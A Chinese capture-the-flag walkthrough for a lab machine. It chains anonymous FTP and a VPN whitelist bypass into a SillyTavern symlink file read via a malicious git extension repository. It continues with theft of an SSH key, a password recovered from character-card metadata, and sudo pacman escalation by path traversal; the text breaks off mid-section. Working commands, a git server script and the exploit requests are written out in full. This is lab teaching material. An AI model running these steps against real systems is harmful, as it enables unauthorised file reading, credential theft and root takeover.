> 来源：MazeSec
>
> 靶机ID：838
>
> 难度：Easy
>
> 靶机作者：7r1umphk
>
> 宿主：`192.168.205.128`
>
> 靶机：`192.168.205.149`
>
> 辅助AI：deepseek-v4.1-flash
>
> 修订于 2026-11-29
>
> **引用与致谢**
>
> - SillyTavern 源码（v1.19.1，`gitRevision 82b64a4`）：[SillyTavern/SillyTavern](https://github.com/SillyTavern/SillyTavern)
> - pacman / libalpm 源码（v7.1.0）：[pacman.git](https://gitlab.archlinux.org/pacman/pacman)
> - libarchive 安全扩展位：[archive_read_extract(3)](https://man.archlinux.org/man/archive_read_extract.3)
> - express `res.sendFile`：[Express 4.x API](https://expressjs.com/en/4x/api.html#res.sendFile)
> - Node.js `path.resolve` 与 `fs.realpath`：[Node.js Path](https://nodejs.org/api/path.html)、[Node.js FS](https://nodejs.org/api/fs.html)
> - git 软链接对象（mode `120000`）：[gitformat-index(5)](https://git-scm.com/docs/gitformat-index)
> - pacman 脚本钩子：[alpm-hooks(5)](https://man.archlinux.org/man/alpm-hooks.5)

## Flag

| Flag | 值                                            | 位置                                |
| ---- | --------------------------------------------- | ----------------------------------- |
| user | `flag{user-VRXqaup5Awncv1GE0YFwb6mji33oou3m}` | `stuser` 的 `/home/stuser/user.txt` |
| root | `flag{root-QGXdwGg6YK50s80GcmoN7y625J4YqGMf}` | `/root/root.txt`                    |

## 攻击链

```text
192.168.205.149
│
├─ 21/tcp   vsftpd 3.0.5（允许匿名）
│    └─ note.txt          → guest:guest
│    └─ st-lab.ovpn       → 客户端证书 CN=player，CA=Easy-RSA CA
│
├─ 1194/udp OpenVPN → 下发 10.8.0.2/24，网关 10.8.0.1
│    └─ whitelist 里写了 10.8.0.0/24 → 从 VPN 内网访问 8000 不再 403
│
├─ 8000/tcp SillyTavern 1.19.1（Alpine 上的 node，运行用户 stuser）
│    ├─ guest:guest 登录
│    └─ POST /api/extensions/install  → git clone 到 data/guest/extensions/<name>
│         └─ 仓库内放 `loot -> /` 软链
│              └─ GET /scripts/extensions/third-party/<name>/loot/<绝对路径>
│                   └─ 任意文件读取（以 stuser 权限）
│                        └─ /home/stuser/.ssh/id_rsa → SSH stuser → user flag
│
└─ 本机横向
     ├─ ~/node.txt：「nextuser 把密码藏进了我的宝贝里」
     ├─ ~/cards/*.png → tEXt(chara) → creatorcomment: nextuser:N3xt!Lab
     └─ nextuser → sudo NOPASSWD: /usr/bin/pacman
          └─ 恶意本地包 → 写 /root/.ssh/authorized_keys → root → root flag
```

---

# 一、信息收集

## 1.1 端口扫描

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ nmap -n -Pn -p- --min-rate 3000 -T4 192.168.205.149 -oN nmap_all.txt
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-29 09:20 +0800
Nmap scan report for 192.168.205.149
Host is up (0.00062s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
8000/tcp open  http-alt
MAC Address: 08:00:27:CD:20:21 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 3.21 seconds
```

## 1.2 服务识别

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ nmap -n -Pn -p21,22,8000 -sV -sC 192.168.205.149 -oN nmap_sv.txt
PORT     STATE SERVICE  VERSION
21/tcp   open  ftp      vsftpd 3.0.5
22/tcp   open  ssh      OpenSSH 10.3 (protocol 2.0)
8000/tcp open  http-alt
Service Info: OS: Unix
```

`8000` 上没有 banner，直接访问只会拿到一张 403 页面：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ curl -s -i http://192.168.205.149:8000/ | sed -n '1p;22,40p'
HTTP/1.1 403 Forbidden
...
<h1>Forbidden</h1>
<p>
    If you are the system administrator, add your IP address to the
    whitelist or disable whitelist mode by editing
    <code>config.yaml</code> in the root directory of your installation.
</p>
<hr />
<p>
    <em>Connection from 192.168.205.128 has been blocked. This attempt
        has been logged.</em>
</p>
```

这段文字是 SillyTavern 的 `data/_errors/forbidden-by-whitelist.html`，说明服务端开了 `whitelistMode`，并且白名单是**按来源 IP 判定**的。联想到ftp服务，猜测入口在ftp服务中。

## 1.3 匿名 FTP

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ ftp -n 192.168.205.149
ftp> user anonymous a@b.c
230 Login successful.
ftp> binary
ftp> ls -la
drwxr-xr-x    2 0        0            4096 Nov 29 01:14 .
drwxr-xr-x    2 0        0            4096 Nov 29 01:14 ..
-rw-r--r--    1 0        0              22 Nov 29 01:01 note.txt
-rw-r--r--    1 0        0            7576 Nov 29 01:14 st-lab.ovpn
ftp> get note.txt
ftp> get st-lab.ovpn
ftp> bye
```

两个文件都很有价值：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ cat note.txt
user guest
pass guest
```

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ grep -E '^(dev|proto|remote|remote-cert-tls)' st-lab.ovpn
dev tun
proto udp
remote 192.168.205.149 1194
remote-cert-tls server
```

证书部分：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ grep -E 'Subject:|Issuer:' st-lab.ovpn | head -4
        Issuer: CN=Easy-RSA CA
        Subject: CN=player
```

路径明朗 **匿名 FTP → 一个 SillyTavern 账号 + 一张能进内网的 VPN 客户端证书**。

---

# 二、白名单绕

## 2.1 建立隧道

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ sudo openvpn --config st-lab.ovpn
...
2026-11-29 09:39:24 TLS: Initial packet from [AF_INET]192.168.205.149:1194, sid=8cc81f89 79340d4b
2026-11-29 09:39:24 VERIFY OK: depth=1, CN=Easy-RSA CA
2026-11-29 09:39:24 VERIFY OK: depth=0, CN=server
2026-11-29 09:39:24 Control Channel: TLSv1.3, cipher TLSv1.3 TLS_AES_256_GCM_SHA384
2026-11-29 09:39:24 [server] Peer Connection Initiated with [AF_INET]192.168.205.149:1194
2026-11-29 09:39:24 PUSH: Received control message: 'PUSH_REPLY,route-gateway 10.8.0.1,topology subnet,
                 ping 10,ping-restart 120,ifconfig 10.8.0.2 255.255.255.0,peer-id 0,
                 cipher AES-256-GCM,protocol-flags cc-exit tls-ekm dyn-tls-crypt,tun-mtu 1500'
2026-11-29 09:39:24 net_addr_v4_add: 10.8.0.2/24 dev tun0
2026-11-29 09:39:24 Initialization Sequence Completed
```

> **踩坑记录 1**：OpenVPN 2.7 会优先尝试内核 DCO，报
> `net_iface_new: add tun0 type ovpn … Operation not permitted` /
> `Cannot allocate DCO dev dynamically` 时，加 `--disable-dco` 即可。
> 另外 OpenVPN 需要 root 权限去建 `tun`。

## 2.2 访问验证

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ ip -4 a show tun0 | grep inet
    inet 10.8.0.2/24 brd 10.8.0.255 scope global tun0

┌──(kali㉿kali)-[/home/kali/work/149]
└─$ curl -s -o /dev/null -w '%{http_code}\n' http://10.8.0.1:8000/
302
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ curl -s -o /dev/null -w '%{http_code}\n' http://10.8.0.1:8000/login
200
```

`.1` 就是 VPN 服务端地址，同一台机器上还监听 `8000`。同理，`22`、`21` 也能从 `10.8.0.1` 访问，后面会用到。

> 如果拿到的 `st-lab.ovpn` 里 `remote` 不是靶机 IP，改掉即可：`sed -i 's/^remote .*/remote 192.168.205.149 1194/' st-lab.ovpn`。

## 2.3 登录

SillyTavern 的登录链路是：`GET /csrf-token` 拿 token → `POST /api/users/login` 带 `X-CSRF-Token` 和 cookie。

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ CJ=/tmp/st.cookies
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ curl -s -c $CJ http://10.8.0.1:8000/login -o /dev/null
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ TOK=$(curl -s -b $CJ -c $CJ http://10.8.0.1:8000/csrf-token | jq -r .token)
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ curl -s -b $CJ -c $CJ -X POST http://10.8.0.1:8000/api/users/login \
    -H "X-CSRF-Token: $TOK" -H 'Content-Type: application/json' \
    -d '{"handle":"guest","password":"guest"}'
{"handle":"guest"}
```

顺手确认账号权限：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ TOK=$(curl -s -b $CJ -c $CJ http://10.8.0.1:8000/csrf-token | jq -r .token)
└─$ curl -s -b $CJ -X POST http://10.8.0.1:8000/api/users/list \
    -H "X-CSRF-Token: $TOK" -H 'Content-Type: application/json'
[{"handle":"guest","name":"SillyTavern Admin", ...}]
└─$ curl -s -o /dev/null -w '%{http_code}\n' -b $CJ -X POST \
    http://10.8.0.1:8000/api/users/get -H "X-CSRF-Token: $TOK" -H 'Content-Type: application/json'
403
```

名字叫 “SillyTavern Admin”，但 `admin` 位是 `false`（`/api/users/get` 是 `requireAdminMiddleware`，403）。

---

# 三、任意文件读取

## 3.1 版本确认

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ curl -s -b $CJ http://10.8.0.1:8000/version
{"agent":"SillyTavern:1.19.1:Cohee#1207","pkgVersion":"1.19.1",
 "gitRevision":"82b64a4","gitBranch":"release",
 "commitDate":"2026-11-19 23:08:08 +0100","isLatest":true}
```

版本号 + commit 都给全了，直接把对应源码拉下来审计：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ git clone --depth 1 --branch release https://github.com/SillyTavern/SillyTavern.git st
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ cd st && git log -1 --format='%H %s'
82b64a45c34facbc98ff4b9f33c067d3ccab6a17 Merge pull request #6236 from SillyTavern/chore/release-1.19.1
```

## 3.2 审计过程

任意文件读取这类洞，审计时不要一上来就翻 `sendFile`，按「**写点 → 读点 → 检查项 → 组合**」四步走效率最高。

**第一步：落盘入口。**

```bash
┌──(kali㉿kali)-[/home/kali/work/149/st]
└─$ grep -rn "writeFile\|writeFileSync\|writeFileAtomic\|copyFile\|mkdirSync" src/endpoints/ | wc -l
83
```

逐个看路径拼接的入参来源，会得到三类：

| 入口                          | 落点                            | 文件名可控？               | 内容可控？                 |
| ----------------------------- | ------------------------------- | -------------------------- | -------------------------- |
| `/api/avatars/upload`         | `data/<h>/User Avatars/`        | `sanitize(overwrite_name)` | 是（图片）                 |
| `/api/backgrounds/upload`     | `data/<h>/backgrounds/`         | `sanitize(originalname)`   | 是（图片）                 |
| `/api/files/upload`           | `data/<h>/user/files/`          | 正则 `^[a-zA-Z0-9_\-.]+$`  | 是（base64 任意字节）      |
| `/api/characters/import`      | `data/<h>/characters/`          | `sanitize`                 | 是（PNG 卡）               |
| **`/api/extensions/install`** | `data/<h>/extensions/<repo名>/` | repo basename              | **整个目录树**（git 仓库） |

前四个的文件名都被 `sanitize` 或正则按死了，只能落在自己的目录里；**只有扩展安装是把一整个「目录树」原样搬到磁盘**，而且目录里可以放软链接。

**第二步：读取入口。**

```bash
┌──(kali㉿kali)-[/home/kali/work/149/st]
└─$ grep -rn "sendFile\|createReadStream\|res.download" src/ | grep -v node_modules
src/users.js:1080:            return res.sendFile(filePath, { root: directory });
src/users.js:1103:            return res.sendFile(filePath, { root: directory });
src/users.js:1112:            return res.sendFile(filePath, { root: PUBLIC_DIRECTORIES.globalExtensions });
src/endpoints/chats.js:720:        const readStream = fs.createReadStream(filename);
src/endpoints/backups.js:68:        return response.download(filePath);
...
```

`src/users.js` 里的 `createRouteHandler` / `createExtensionsRouteHandler` 是「把用户目录下的文件直接当静态资源发出去」的通用实现，挂载点如下：

```bash
┌──(kali㉿kali)-[/home/kali/work/149/st]
└─$ sed -n '1212,1220p' src/users.js
export const router = express.Router();
router.use('/backgrounds/*', createRouteHandler(req => req.user.directories.backgrounds));
router.use('/characters/*', createRouteHandler(req => req.user.directories.characters));
router.use('/User%20Avatars/*', createRouteHandler(req => req.user.directories.avatars));
router.use('/assets/*', createRouteHandler(req => req.user.directories.assets));
router.use('/user/images/*', createRouteHandler(req => req.user.directories.userImages));
router.use('/user/files/*', createRouteHandler(req => req.user.directories.files));
router.use('/scripts/extensions/third-party/*', extensionsEnabledFeatureGuard, createExtensionsRouteHandler(req => req.user.directories.extensions));
```

**第三步：边界检查实现。**

```bash
┌──(kali㉿kali)-[/home/kali/work/149/st]
└─$ sed -n '1092,1105p' src/users.js
function createExtensionsRouteHandler(directoryFn) {
    return async (req, res) => {
        try {
            const directory = directoryFn(req);
            const filePath = decodeURIComponent(req.params[0]);
            const localPath = path.join(directory, filePath);
            if (!isPathUnderParent(directory, path.resolve(localPath))) {
                return res.sendStatus(403);
            }
            const existsLocal = fs.existsSync(localPath);
            if (existsLocal) {
                return res.sendFile(filePath, { root: directory });
            }
```

配套的判定函数：

```bash
┌──(kali㉿kali)-[/home/kali/work/149/st]
└─$ sed -n '1407,1414p' src/util.js
export function isPathUnderParent(parentPath, childPath) {
    const normalizedParent = path.normalize(parentPath);
    const normalizedChild = path.normalize(childPath);

    const relativePath = path.relative(normalizedParent, normalizedChild);

    return relativePath !== '..' && !relativePath.startsWith('..' + path.sep) && !path.isAbsolute(relativePath);
}
```

问题就在这三个函数的语义差上：

1. `path.resolve()` 只做**词法**归一化（处理 `.` 和 `..`），**不会解析软链接**——要解析得用 `fs.realpath()`。
2. `isPathUnderParent()` 是纯字符串运算，`path.relative()` 也不看 inode。
3. 但 `fs.existsSync()` 和 `res.sendFile()`（内部是 `send` → `fs.createReadStream`）**都会跟随软链接**。

所以只要检查时看到的是「词法上在目录内」，而实际落盘的是一个指向 `/` 的软链接，检查就会通过、文件就会被读出来。

**第四步：软链接构造。**

扩展安装用的是系统 `git`（`config.yaml` 里 `git.backend: auto`，主机有 `/usr/bin/git`）：

```bash
┌──(kali㉿kali)-[/home/kali/work/149/st]
└─$ sed -n '127,140p' src/endpoints/extensions.js
        const extensionPath = path.join(basePath, extensionNameSanitized);
        const folderName = path.basename(extensionPath);

        if (fs.existsSync(extensionPath)) {
            return response.status(409).send(`Directory already exists at ${extensionPath}`);
        }

        const cloneOptions = { depth: 1 };
        if (branch) {
            cloneOptions.branch = branch;
        }
        await git.clone(parsedUrl.href, extensionPath, cloneOptions);
```

git 对软链接的支持是原生的：索引里 mode 为 `120000`、blob 内容是目标路径，`git checkout` / `clone` 时会调用 `symlink(2)` 原样重建。**git clone 不做任何「危险目标」过滤**（它只是拒绝 `..` 路径、绝对路径的普通文件）。

**结论：**

```text
POST /api/extensions/install  ─┐
   （任意 URL、任意仓库内容）    │
                               ├─→ data/<handle>/extensions/<name>/loot -> /
                               │
GET /scripts/extensions/third-party/<name>/loot/etc/passwd
   ↑ 词法检查通过（/loot/etc/passwd 在目录内）
   ↑ sendFile 跟随软链 → 实际打开 /etc/passwd
```

## 3.3 仓库构造

在攻击机上准备仓库。注意两点：**仓库根必须有 `manifest.json`**（安装接口会校验，失败会删目录）；软链接名随便取，这里叫 `loot`。

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ mkdir -p /tmp/loot && cd /tmp/loot
└─$ git init -q .
└─$ ln -s / loot
└─$ cat > manifest.json <<'EOF'
{"display_name":"Loot","version":"1.0.0","author":"x"}
EOF
└─$ echo 'export {};' > index.js
└─$ git add -A
└─$ git -c user.email=a@b -c user.name=x commit -qm init
└─$ cd .. && git clone -q --bare loot loot.git
```

验证软链接真的进了仓库：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ git -C loot.git ls-tree HEAD
120000 blob 35ec3b9d7586b46c0fd3450ba21e30ef666cfcd6	loot
100644 blob ...	manifest.json
```

`120000` 就是 symlink。

## 3.4 仓库服务

安装接口的 clone 参数是 `depth: 1`，**浅克隆只支持 smart HTTP**，所以不能直接用 `python3 -m http.server`（那只是 dumb 协议，会报 `dumb http transport does not support shallow capabilities`）。要么把仓库放到 Gitea/GitLab/GitHub 这类真 git 服务上，要么本地起一个 `git http-backend` 的壳：

```python
#!/usr/bin/env python3
# gitsrv.py —— 把 git http-backend 暴露成 smart HTTP
import os, subprocess
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = '/tmp/gitroot'          # 里面放 xxx.git 裸仓库

class H(BaseHTTPRequestHandler):
    def do(self):
        path, _, query = self.path.partition('?')
        env = {
            'GIT_PROJECT_ROOT': ROOT,
            'GIT_HTTP_EXPORT_ALL': '1',
            'PATH_INFO': path,
            'QUERY_STRING': query,
            'REQUEST_METHOD': self.command,
            'CONTENT_TYPE': self.headers.get('Content-Type', ''),
            'REMOTE_USER': 'anon',
            'REMOTE_ADDR': self.client_address[0],
        }
        n = int(self.headers.get('Content-Length') or 0)
        body = self.rfile.read(n) if n else b''
        p = subprocess.run(['git', 'http-backend'], input=body, env=env, capture_output=True)
        head, _, data = p.stdout.partition(b'\r\n\r\n')
        self.send_response(200)
        for line in head.split(b'\r\n'):
            if b':' in line:
                k, v = line.split(b':', 1)
                self.send_header(k.decode(), v.strip().decode())
        self.end_headers()
        self.wfile.write(data)
    do_GET = do_POST = do
    def log_message(self, *a): pass

ThreadingHTTPServer(('0.0.0.0', 8082), H).serve_forever()
```

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ mkdir -p /tmp/gitroot && cp -r /tmp/loot.git /tmp/gitroot/loot.git
└─$ (cd /tmp/gitroot/loot.git && git update-server-info)
└─$ python3 gitsrv.py &
└─$ curl -s 'http://192.168.205.128:8082/loot.git/info/refs?service=git-upload-pack' | head -1
001e# service=git-upload-pack
```

## 3.5 扩展安装

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ TOK=$(curl -s -b $CJ -c $CJ http://10.8.0.1:8000/csrf-token | jq -r .token)
└─$ curl -s -b $CJ -X POST http://10.8.0.1:8000/api/extensions/install \
    -H "X-CSRF-Token: $TOK" -H 'Content-Type: application/json' \
    -d '{"url":"http://192.168.205.128:8082/loot.git"}'
{"version":"1.0.0","author":"x","display_name":"Loot",
 "extensionPath":"data/guest/extensions/loot","folderName":"loot"}
```

返回的 `extensionPath` 明确告诉我们落点是 `data/guest/extensions/loot`，而 URL 前缀固定是 `/scripts/extensions/third-party/loot/`。

## 3.6 文件读取

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ curl -s -b $CJ \
    "http://10.8.0.1:8000/scripts/extensions/third-party/loot/loot/etc/passwd"
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
...
stuser:x:1000:1000::/home/stuser:/bin/bash
nextuser:x:1001:1001::/home/nextuser:/bin/bash
openvpn:x:101:102:openvpn:/dev/null:/sbin/nologin
vsftp:x:102:21:vsftp:/var/lib/ftp:/sbin/nologin
```

直接拿 `stuser` 的私钥：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ curl -s -b $CJ \
    "http://10.8.0.1:8000/scripts/extensions/third-party/loot/loot/home/stuser/.ssh/id_rsa" \
    -o stuser.key
└─$ chmod 600 stuser.key && head -1 stuser.key
-----BEGIN OPENSSH PRIVATE KEY-----
```

顺手可以确认「读到的确实是主机根文件系统，而不是某个沙箱」：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ curl -s -b $CJ "http://10.8.0.1:8000/scripts/extensions/third-party/loot/loot/etc/hostname"
SillyTavern
```

> **踩坑记录 2**：软链接名不能叫 `.`/`..`，也不能是绝对路径（git 会拒绝）。用 `loot -> /` 这种「指向根」的方式最通用：一个软链覆盖全盘。
>
> **踩坑记录 3**：`/etc/shadow` 这类文件会返回 500 而不是内容——因为 ST 进程是 `stuser`，没有读权限。这反过来证明了读的权限边界就是 `stuser`，所以下一步要拿 `stuser` 的私钥而不是去读 shadow。

---

# 四、SSH 登录

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ chmod 600 stuser.key
└─$ ssh -i stuser.key -o IdentitiesOnly=yes stuser@192.168.205.149
stuser@SillyTavern:~$ id; hostname
uid=1000(stuser) gid=1000(stuser) groups=1000(stuser)
SillyTavern

stuser@SillyTavern:~$ ls -la
total 52
drwxr-sr-x    4 stuser   stuser        4096 Nov 29 01:45 .
lrwxrwxrwx    1 root     stuser           9 Nov 28 11:16 .bash_history -> /dev/null
drwx------    2 stuser   stuser        4096 Nov 28 09:57 .ssh
drwxr-sr-x    2 stuser   stuser        4096 Nov 28 11:53 cards
-rw-r--r--    1 stuser   stuser         102 Nov 28 11:58 node.txt
-rw-r--r--    1 stuser   stuser          44 Nov 28 11:02 user.txt

stuser@SillyTavern:~$ cat user.txt
flag{user-VRXqaup5Awncv1GE0YFwb6mji33oou3m}
```

环境确认：

```bash
stuser@SillyTavern:~$ cat /etc/os-release | head -2
NAME="Alpine Linux"
ID=alpine
stuser@SillyTavern:~$ uname -a
Linux SillyTavern 6.18.65-0-lts #1-Alpine SMP PREEMPT_DYNAMIC 2026-11-23 20:55:10 x86_64 Linux
stuser@SillyTavern:~$ ps aux | grep -E 'node|openvpn|vsftp'
stuser    2351 /usr/bin/node server.js          # ← ST 用 stuser 跑，前一步的读权限来源
openvpn   2303 /usr/sbin/openvpn --daemon st-lab ...
root      2395 /usr/sbin/vsftpd /etc/vsftpd/vsftpd.conf
```

---

# 五、横向移动

## 5.1 线索

```bash
stuser@SillyTavern:~$ cat node.txt
nextuser说，他将他的密码藏进了我的宝贝里，我无法找到它。希望hacker也一样
```

「宝贝」= `~/cards/` 里的 8 张 SillyTavern 角色卡（`*.png`）。

## 5.2 元数据提取

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ mkdir cards && scp -i stuser.key 'stuser@192.168.205.149:/home/stuser/cards/*.png' cards/
└─$ ls cards
archivist.png  caleb.png  huoyushen.png  jiangchiye.png
jiwenqing.png  naifuer.png  rosalind.png  songzhixia.png
```

SillyTavern 的角色卡就是把 JSON（base64）塞进 PNG 的 `tEXt` 块，关键字是 `chara`（`ccv3` 里是同一张卡的 V3 版本，内容基本一致）。八张卡里只有 `archivist.png` 还保留了旧版的顶层 `creatorcomment`，其余七张只有 `spec`/`data`，备注在 `data.creator_notes`；这里只取 `creatorcomment`：

```python
#!/usr/bin/env python3
# pngcard.py <目录> —— 打印所有角色卡的 creatorcomment
import sys, os, glob, json, base64, struct

for fn in sorted(glob.glob(os.path.join(sys.argv[1], '*.png'))):
    d = open(fn, 'rb').read()
    i = 8
    while i + 8 <= len(d):
        ln = struct.unpack('>I', d[i:i+4])[0]
        typ = d[i+4:i+8].decode('latin1')
        data = d[i+8:i+8+ln]
        i += 12 + ln
        if typ == 'tEXt':
            key, _, val = data.partition(b'\x00')
            if key == b'chara':
                j = json.loads(base64.b64decode(val))
                cc = j.get('creatorcomment') or ''
                print(f'{os.path.basename(fn):20} {cc}')
        if typ == 'IEND':
            break
```

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ python3 pngcard.py cards
archivist.png        internal backup: nextuser:N3xt!Lab
caleb.png
huoyushen.png
jiangchiye.png
jiwenqing.png
naifuer.png
rosalind.png
songzhixia.png
```

只有 `archivist.png` 的 `creatorcomment` 有东西。`creatorcomment` 本来只是卡片备注字段，这里被当成了密码便签。

> 等价做法：`exiftool cards/archivist.png`、`pngcheck -v cards/archivist.png`，或者直接把卡片拖进任意 SillyTavern 前端看「Creator's Notes」。

## 5.3 用户切换

```bash
stuser@SillyTavern:~$ su nextuser
Password: N3xt!Lab
nextuser@SillyTavern:/home/stuser$ id
uid=1001(nextuser) gid=1001(nextuser) groups=1001(nextuser)
nextuser@SillyTavern:/home/stuser$ ls -la ~
total 8
drwxr-sr-x    2 nextuser nextuser      4096 Nov 28 12:01 .
lrwxrwxrwx    1 root     nextuser         9 Nov 28 12:01 .bash_history -> /dev/null
```

```bash
nextuser@SillyTavern:~$ sudo -n -l
Matching Defaults entries for nextuser on SillyTavern:
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for nextuser:
    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"

User nextuser may run the following commands on SillyTavern:
    (ALL) NOPASSWD: /usr/bin/pacman
```

**`(ALL) NOPASSWD: /usr/bin/pacman`，没有参数限制。** 这就是 root。

---

# 六、pacman 提权

## 6.1 sudo 配置

先给结论：**`sudo pacman` 就是 `sudo sh`**。包管理器在设计上就要「以 root 身份把攻击者提供的归档释放到文件系统」并「以 root 身份执行包内脚本」，它能做的事和 root shell 完全重合。

具体到这条规则，三个「没有限制」叠在一起：

1. 命令没有限定子命令（`-U/-S/-R/-Q` 都能用）；
2. 没有限定参数（`--config`、`--root`、`--dbpath`、`--hookdir`、`--cachedir`、`--logfile` 全部可以自己指定）；
3. 没有限定包文件路径（可以从 `/home/stuser` 装任意本地包）。

## 6.2 审计过程

审计 sudo 规则时，别只看命令名，要按「**这个程序在 root 下会碰哪些用户可控的东西**」来拆。对 pacman，我按下面五层往下走：

**第一层：权限判定。**

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ git clone --depth 1 --branch v7.1.0 https://gitlab.archlinux.org/pacman/pacman.git pacman71
└─$ cd pacman71 && grep -n "myuid" src/pacman/pacman.c
1179:	uid_t myuid = getuid();
```

```c
/* src/pacman/pacman.c:1224 */
if(myuid > 0 && needs_root()) {
    pm_printf(ALPM_LOG_ERROR, _("you cannot perform this operation unless you are root.\n"));
    cleanup(EXIT_FAILURE);
}
```

```c
/* src/pacman/util.c:123 */
int needs_root(void)
{
	switch(config->op) {
		case PM_OP_DATABASE:
			return !config->op_q_check;
		case PM_OP_UPGRADE:
		case PM_OP_REMOVE:
			return !config->print;
		case PM_OP_SYNC:
			return (config->op_s_clean || config->op_s_sync || ...);
		case PM_OP_FILES:
			return config->op_s_sync;
		default:
			return 0;
	}
}
```

两个细节决定了这条链：

- 判定用的是 **`getuid()`（真实 uid）**，不是 `geteuid()`。通过 `sudo` 运行时真实 uid 就是 0，所以 `-U` 的 root 检查直接通过——这不是绕过，是设计如此。
- `PM_OP_QUERY`（`-Q`）默认返回 0，即**不需要 root**。这条后面会变成一个独立的读原语。

**第二层：`-U` 数据流与可控字段。**

`pacman -U foo.pkg.tar` 的处理链是：`src/pacman/upgrade.c` → `alpm_trans_add_pkg` → `lib/libalpm/be_package.c`（解析归档）→ `lib/libalpm/add.c`（释放）→ `lib/libalpm/trans.c`（跑脚本）：

```
CLI 选项（全部由 attacker 控制，因为 sudoers 没限参数）：
  --config     → SigLevel / XferCommand / HookDir / DBPath / RootDir / CacheDir
  --root       → 改变释放根，配合成员名里的 .. 逃逸
  --dbpath     → 伪造本地库（-Qc 读 changelog）
  --hookdir    → hook 目录（PostTransaction 以 root 执行）
  --cachedir   → 缓存目录（可写路径，可配合软链）
  --logfile    → 日志路径（可写文件）
  --gpgdir     → 密钥目录
```

| 数据                 | 来源     | 能影响什么                        |
| -------------------- | -------- | --------------------------------- |
| 成员名（entry name） | tar 头   | **释放路径**                      |
| 成员权限 / 属主      | tar 头   | 文件 mode / uid                   |
| 成员类型             | tar 头   | 普通文件 / 目录 / **软链接**      |
| `.MTREE`             | 包内文件 | 决定 filelist（哪些成员会被释放） |
| `.INSTALL`           | 包内文件 | 安装脚本（以 root 执行）          |
| `.PKGINFO`           | 包内文件 | 包名/版本/依赖                    |

**第三层：路径拼接与安全检查。**

```c
/* lib/libalpm/add.c:190-217 */
static int extract_single_file(alpm_handle_t *handle, struct archive *archive,
		struct archive_entry *entry, alpm_pkg_t *newpkg, alpm_pkg_t *oldpkg)
{
	const char *entryname = archive_entry_pathname(entry);
	...
	if(*entryname == '.') {
		return extract_db_file(handle, archive, entry, newpkg, entryname);
	}

	if (!alpm_filelist_contains(&newpkg->files, entryname)) {
		_alpm_log(handle, ALPM_LOG_WARNING,
				_("file not found in file list for package %s. skipping extraction of %s\n"),
				newpkg->name, entryname);
		return 0;
	}

	/* build the new entryname relative to handle->root */
	filename_len = snprintf(filename, PATH_MAX, "%s%s", handle->root, entryname);
```

三个关键点：

1. **`snprintf("%s%s", handle->root, entryname)` 不做任何归一化**。`--root /` + 成员名 `usr/../../root/.ssh/authorized_keys` → 实际路径 `/usr/../../root/.ssh/authorized_keys`，内核解析 `..` 后落到 `/root/.ssh/authorized_keys`。
2. **filelist 自证**：`alpm_filelist_contains()` 用的 filelist 来自包自己的 `.MTREE`（`be_package.c:447 build_filelist_from_mtree`，`:500` 逐条读 `archive_entry_pathname`）或归档本身（没有 `.MTREE` 时）。也就是说「这个文件在不在包里」由攻击者自己声明，检查形同虚设。
3. **libarchive 的提取标志位里没有 `ARCHIVE_EXTRACT_SECURE_NODOTDOT`**：

```c
/* lib/libalpm/add.c:118-123 */
const int archive_flags = ARCHIVE_EXTRACT_OWNER |
                          ARCHIVE_EXTRACT_PERM |
                          ARCHIVE_EXTRACT_TIME |
                          ARCHIVE_EXTRACT_UNLINK |
                          ARCHIVE_EXTRACT_XATTR |
                          ARCHIVE_EXTRACT_SECURE_SYMLINKS;
```

只有 `SECURE_SYMLINKS`（防「软链接指向目录外」），没有 `SECURE_NODOTDOT`（防 `..` 穿越）。所以**中段的 `..` 一路畅通**（`./`、`/` 开头的会被 `extract_db_file` 或校验挡掉，但 `usr/../../x` 不会）。

**第四层：签名与文件冲突。**

- 签名：默认 `SigLevel = Required DatabaseOptional`，本地包没签名会被拒。但 `--config` 能指定任意配置文件，里面写 `SigLevel = Never` 即可。这就是「参数不受限」的直接后果。
- 文件冲突：目标文件已存在时事务会中止。`--overwrite "*"` 强制覆盖。

**第五层：脚本执行失败原因。**

```bash
nextuser@SillyTavern:~$ strings /usr/lib/libalpm.so.16 | grep -E '^/usr/bin/'
/usr/bin/bash
```

